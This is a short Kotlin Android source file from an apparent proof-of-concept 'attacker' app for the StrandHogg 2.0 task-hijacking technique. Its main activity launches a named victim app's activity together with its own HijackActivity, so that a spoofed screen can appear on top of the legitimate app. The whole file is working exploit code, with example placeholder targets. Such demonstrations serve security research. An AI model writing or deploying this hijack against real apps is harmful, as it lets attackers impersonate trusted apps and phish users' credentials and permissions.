package com.example.strandhogg_2_attacker

import android.content.ComponentName
import android.content.Intent
import android.os.Bundle
import androidx.activity.ComponentActivity

private const val VICTIM_PACKAGE = "com.example.strandhogg_2_legitimate"
private const val VICTIM_ACTIVITY = "com.example.strandhogg_2_legitimate.MainActivity"

class MainActivity : ComponentActivity() {
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        val victimIntent = Intent().apply {
            component = ComponentName(VICTIM_PACKAGE, VICTIM_ACTIVITY)
            addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
        }
        val hijackIntent = Intent(this, HijackActivity::class.java)

        startActivities(arrayOf(victimIntent, hijackIntent))
        finish()
    }
}
